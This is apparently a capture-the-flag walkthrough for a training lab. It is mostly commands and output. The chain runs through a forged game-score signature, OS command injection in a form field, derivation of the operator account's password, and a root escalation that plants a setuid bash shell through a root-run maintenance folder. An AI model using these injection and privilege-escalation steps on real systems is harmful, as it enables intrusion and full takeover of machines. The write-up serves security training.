Link [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)
Difficulty: Easy


# Enumeration
### nmap 
```shell
PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 6c:99:27:ba:8f:5d:08:2f:27:d3:02:1f:a7:e5:0d:f7 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBAFGtUIvRhC+jHdayVg7AbArP0MBDEy8PcFXU6wr21xAxYYHUKlnMIgmJMm+/WqO2DnDcvFCbhBTryC/oEZdw5U=
|   256 32:7d:53:51:59:e4:3a:46:47:de:21:5c:ce:98:10:b7 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOZaJH6oQUZ5lXPVOv3ZbFuL6k/6Sc1RUoVqbS4W7nlh
31337/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.9 (Python 3.12.3)
| http-methods: 
|_  Supported Methods: HEAD OPTIONS GET
|_http-title: Cypher Creek Ransom Portal
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|phone|specialized
Running (JUST GUESSING): Linux 5.X|6.X|4.X (96%), Google Android 10.X|11.X|12.X (93%), Adtran embedded (92%)
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:6 cpe:/o:linux:linux_kernel:4 cpe:/o:google:android:10 cpe:/o:google:android:11 cpe:/o:google:android:12 cpe:/h:adtran:424rg
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 5.14 - 6.8 (96%), Linux 4.15 - 5.19 (96%), Linux 4.15 (96%), Linux 5.4 - 5.15 (96%), Android 10 - 12 (Linux 4.14 - 4.19) (93%), Adtran 424RG FTTH gateway (92%), Android 10 - 11 (Linux 4.9 - 4.14) (92%), Android 12 (Linux 5.4) (92%), Android 9 - 11 (Linux 4.9 - 4.14) (92%), Linux 2.6.32 (92%)
```
## SSH 
```shell
┌──(kali㉿kali)-[~]
└─$ ssh root@10.48.146.233   
The authenticity of host '10.48.146.233 (10.48.146.233)' can't be established.
ED25519 key fingerprint is: SHA256:XU9b53WQPveHveShUdw9pHjrxZ3aKoLrwxRAOpRPkzw
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.48.146.233' (ED25519) to the list of known hosts.
root@10.48.146.233: Permission denied (publickey).
```
SSH requires publickey to authenticate

## HTTP (31337)
<img width="1920" height="955" alt="Screenshot_2026-12-12_01_02_12" src="https://github.com/user-attachments/assets/0f46baf3-1b70-47a4-ac51-23c578a636a1" />

### `/static/game.js`
```js
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  const resultEl = document.getElementById("result-message");
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  } else if (data.ok) {
    resultEl.textContent = "Not this time. Nobody beats the Yeti's game.";
  } else {
    resultEl.textContent = "Error: " + data.error;
  }
}
```
so to submit the score the site uses a function called `submitScore`  to send the final score with the given `SCORE_SECRET`

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
```

# Payload
```
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ cat payload.py         
import hmac
import hashlib
import json, subprocess

key = b"yeti-loves-round-numbers"
score = 1000
signature = hmac.new(key,str(score).encode(),hashlib.sha256).hexdigest()

payload = json.dumps({"score": score, "sig": signature})

out = subprocess.check_output([
    "curl", "-s", "-c", "/tmp/cookies.txt", "-b", "/tmp/cookies.txt",
    "-X", "POST", "http://10.48.146.233:31337/api/score",
    "-H", "Content-Type: application/json",
    "-d", payload
]).decode()
print(out)
```

The pay load will forge a signature with sha256 with 2 components `SCORE_SECRET` and `score`. In this case, the score is 1000, then using subprocess libraries to send the payload  and save the cookies at `/tmp/cookies.txt`

```
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt  http://10.48.146.233:31337/vault
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Cypher Stream — File Recovery</title>
<link rel="stylesheet" href="/static/style.css">
</head>
<body>
<div class="wrap">
  <h1>❄ Impossible. But here you are. ❄</h1>
  <p class="lede">
    Nobody wins the Yeti's game. Nobody. The prize vault opened for you
    anyway — and the Yeti, showman that he is, keeps his word. The Cypher
    Stream still holds every file it swallowed. Name a household and the relay
    will pull their files back out of the stream and restore them.
  </p>

  <p class="flag">THM{never_trust_a_client_side_scoreboard}</p>

  <div id="recover-panel">
    <h2>File recovery</h2>
    <p class="hint">Enter a household to recover its files from the Cypher Stream.</p>
    <form id="recover-form">
      <input type="text" id="household" name="household" placeholder="e.g. creekside_inn" autocomplete="off">
      <button type="submit">Recover</button>
    </form>
    <pre id="recover-output"></pre>
  </div>
</div>
<script src="/static/vault.js"></script>
</body>
</html>
```

## `/static/vault.js`
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/static/vault.js
document.getElementById("recover-form").addEventListener("submit", async (e) => {
  e.preventDefault();
  const household = document.getElementById("household").value;
  const res = await fetch("/api/recover", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "household=" + encodeURIComponent(household),
  });
  const data = await res.json();
  document.getElementById("recover-output").textContent = data.output || data.error || "";
});
```
### OS Command Injection
By appending the query with `;` I could add commands to execute
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; id;'
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nuid=1001(relay) gid=1001(relay) groups=1001(relay)\n"}
```


```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; pwd;'   
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\n/home/relay/relay-app\n"}
```

```
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; cat /home/relay/user.txt; ls /opt'
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nTHM{the_stream_gives_up_its_files}\ncypher-stream\n"}
```

## `/opt/cypher-stream` folder 
```
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; cat /opt/cypher-stream/flag_enum.txt;' 
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nTHM{the_key_was_hiding_in_the_comments}\n"}
```

Let's get the content of `keygen.py`
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; cat /opt/cypher-stream/keygen.py;'    
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\n#!/usr/bin/env python3\n\"\"\"\nCypher Stream relay. Operator key rotation utility.\n\nInternal tool. Regenerates the operator maintenance account's password\nwhenever the relay is re-imaged, so we never ship the same password twice\nacross deployments. Derives from the box's own hostname plus our fixed\nrotation salt. Deterministic, no state to lose, no secret to leak in\na config file.\n\nDo not commit the salt anywhere public. (B.)\n\"\"\"\nimport hashlib\nimport socket\n\nROTATION_SALT = \"ransommit-cypher-2026\"\n\n\ndef operator_password() -> str:\n    hostname = socket.gethostname()\n    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()\n    return digest[:16]\n\n\nif __name__ == \"__main__\":\n    print(operator_password())\n"}
```
But with better format

```python
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"


def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]


if __name__ == "__main__":
    print(operator_password())
```

The hostname is `tryhackme-2404`
### Running the script
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; /opt/cypher-stream/keygen.py;'
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\n88986b5ea2e6d9c5\n"}
```
-> by running the script I get the password for operator maintenance 

### Viewing the `recover.sh`
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; cat /opt/cypher-stream/recover.sh;'
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\n#!/bin/bash\n#\n# Cypher Stream file recovery helper.\n#\n# Pulls a household's bundle back out of the stream queue and restores it.\n# Called by the ransom portal's prize vault once a winner is verified.\n#\n# Internal tool, kept simple on purpose. The portal passes the household\n# name straight through. (B.)\n#\nname=\"$1\"\nqueue=\"/opt/cypher-stream/queue\"\nenc=\"${queue}/${name}.enc\"\n\necho \"[recover] searching the Cypher Stream for '${name}'...\"\n\nif [ -f \"$enc\" ]; then\n    size=$(stat -c%s \"$enc\" 2>/dev/null)\n    echo \"[recover] found ${name}.enc (${size} bytes)\"\n    echo \"[recover] decrypting bundle from the stream...\"\n    echo \"[recover] restoring files to ${name}... done.\"\n    echo \"[recover] ${name}'s files are back. The Yeti keeps his word.\"\nelse\n    echo \"[recover] no bundle for '${name}' in the stream.\"\n    echo \"[recover] check the household name and try again.\"\nfi\n"}
```

```bash
#!/bin/bash
#
# Cypher Stream file recovery helper.
#
# Pulls a household's bundle back out of the stream queue and restores it.
# Called by the ransom portal's prize vault once a winner is verified.
#
# Internal tool, kept simple on purpose. The portal passes the household
# name straight through. (B.)
#
name="$1"
queue="/opt/cypher-stream/queue"
enc="${queue}/${name}.enc"

echo "[recover] searching the Cypher Stream for '${name}'..."

if [ -f "$enc" ]; then
    size=$(stat -c%s "$enc" 2>/dev/null)
    echo "[recover] found ${name}.enc (${size} bytes)"
    echo "[recover] decrypting bundle from the stream..."
    echo "[recover] restoring files to ${name}... done."
    echo "[recover] ${name}'s files are back. The Yeti keeps his word."
else
    echo "[recover] no bundle for '${name}' in the stream."
    echo "[recover] check the household name and try again."
fi
```

### Viewing `relay-maintenance-runner.py`
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode 'household=; cat /opt/cypher-stream/relay-maintenance-runner.py;'
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\n#!/usr/bin/env python3\n\"\"\"\nRelay maintenance runner.\n\nThe operator account is not trusted with sudo. Anything operator needs\ndone that requires root gets dropped in their maintenance directory\ninstead and actioned on the next pass.\n\"\"\"\nimport os\nimport pwd\nimport stat\nimport subprocess\nimport time\n\nTASKS_DIR = \"/home/operator/maintenance\"\nOPERATOR_UID = pwd.getpwnam(\"operator\").pw_uid\n\n\ndef process_once():\n    if not os.path.isdir(TASKS_DIR):\n        return\n    for name in os.listdir(TASKS_DIR):\n        path = os.path.join(TASKS_DIR, name)\n        try:\n            st = os.lstat(path)\n        except FileNotFoundError:\n            continue\n        if not stat.S_ISREG(st.st_mode):\n            continue\n        if st.st_uid != OPERATOR_UID:\n            continue\n        time.sleep(2)\n        try:\n            subprocess.run([\"/bin/bash\", path], timeout=10)\n        except Exception:\n            pass\n        try:\n            os.remove(path)\n        except FileNotFoundError:\n            pass\n\n\nif __name__ == \"__main__\":\n    while True:\n        process_once()\n        time.sleep(3)\n"}
```

```python
#!/usr/bin/env python3
"""
Relay maintenance runner.

The operator account is not trusted with sudo. Anything operator needs
done that requires root gets dropped in their maintenance directory
instead and actioned on the next pass.
"""
import os
import pwd
import stat
import subprocess
import time

TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid


def process_once():
    if not os.path.isdir(TASKS_DIR):
        return
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        try:
            subprocess.run(["/bin/bash", path], timeout=10)
        except Exception:
            pass
        try:
            os.remove(path)
        except FileNotFoundError:
            pass


if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

# Compromising `operator`
with the help of keygen, I could get the password of `operator` easily
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode "household=; printf '%s\n' '88986b5ea2e6d9c5' | su operator -c 'id; whoami'; true;"
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nPassword: uid=1002(operator) gid=37(operator) groups=37(operator)\noperator\n"}
```
### Enumerating `/home/operator/`
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode "household=; printf '%s\n' '88986b5ea2e6d9c5' | su operator -c 'ls -la /home/operator/maintenance; cat /home/operator/README;' true;" 
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nPassword: total 8\ndrwx------ 2 operator operator 4096 Oct 26 18:04 .\ndrwxr-x--- 3 operator operator 4096 Nov  5 12:07 ..\nOperator,\n\nYou don't get sudo. You know why. Whatever needs doing that requires\nroot, a restart, a cleanup, a config reload, drop it in maintenance/\nand it gets picked up and actioned within a few seconds.\n\nDon't make me regret this.\n\n(Y.)\n"}

```

From this I return to `relay-maintenance-runner.py` , The script is a periodic task running on target with privileged execution happen to be inside /maintenance folder and it uses `/bin/bash` as  a subproces
Here is the payload
```
#!/bin/bash
ls -la /root > /tmp/root_info.txt
cat /root/*.txt >> /tmp/root_info.txt 2>/dev/null
cp /bin/bash /tmp/rootshell
chmod 4755 /tmp/rootshell
chmod 644 /tmp/root_info.txt
```

### Executing the payload 
```
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ B64=$(printf '%s\n' \
  '#!/bin/bash' \
  'ls -la /root > /tmp/root_info.txt' \
  'cat /root/*.txt >> /tmp/root_info.txt 2>/dev/null' \
  'cp /bin/bash /tmp/rootshell' \
  'chmod 4755 /tmp/rootshell' \
  'chmod 644 /tmp/root_info.txt' | base64 -w0)
                                                                                                                                                        
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode "household=; printf '%s\n' '88986b5ea2e6d9c5' | su operator -c 'mkdir -p  ~/maintenance && echo $B64 | base64 -d > ~/maintenance/run.sh && chmod +x ~/maintenance/run.sh'; true"
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nPassword: "}
```

Now wait and 
```shell
┌──(kali㉿kali)-[~/THM/SQ1]
└─$ curl -s -b /tmp/cookies.txt http://10.48.173.66:31337/api/recover -X POST -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode "household=; cat /tmp/root_info.txt; true"                                                            
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\ntotal 44\ndrwx------  6 root root 4096 Nov  5 12:09 .\ndrwxr-xr-x 22 root root 4096 Dec 12 07:29 ..\n-rw-------  1 root root    5 Feb 17  2026 .bash_history\n-rw-r--r--  1 root root 3106 Dec  5  2019 .bashrc\ndrwx------  2 root root 4096 Oct 26 17:57 .cache\ndrwxr-xr-x  3 root root 4096 Oct 22  2024 .local\n-rw-r--r--  1 root root  161 Dec  5  2019 .profile\ndrwx------  2 root root 4096 Oct 22  2024 .ssh\n-rw-------  1 root root  219 Sep 29 06:54 callback.conf\n-rw-------  1 root root   31 Nov  5 12:07 root.txt\ndrwxr-xr-x  4 root root 4096 Oct 22  2024 snap\nTHM{the_yeti_trusted_too_soon}\n"}

```
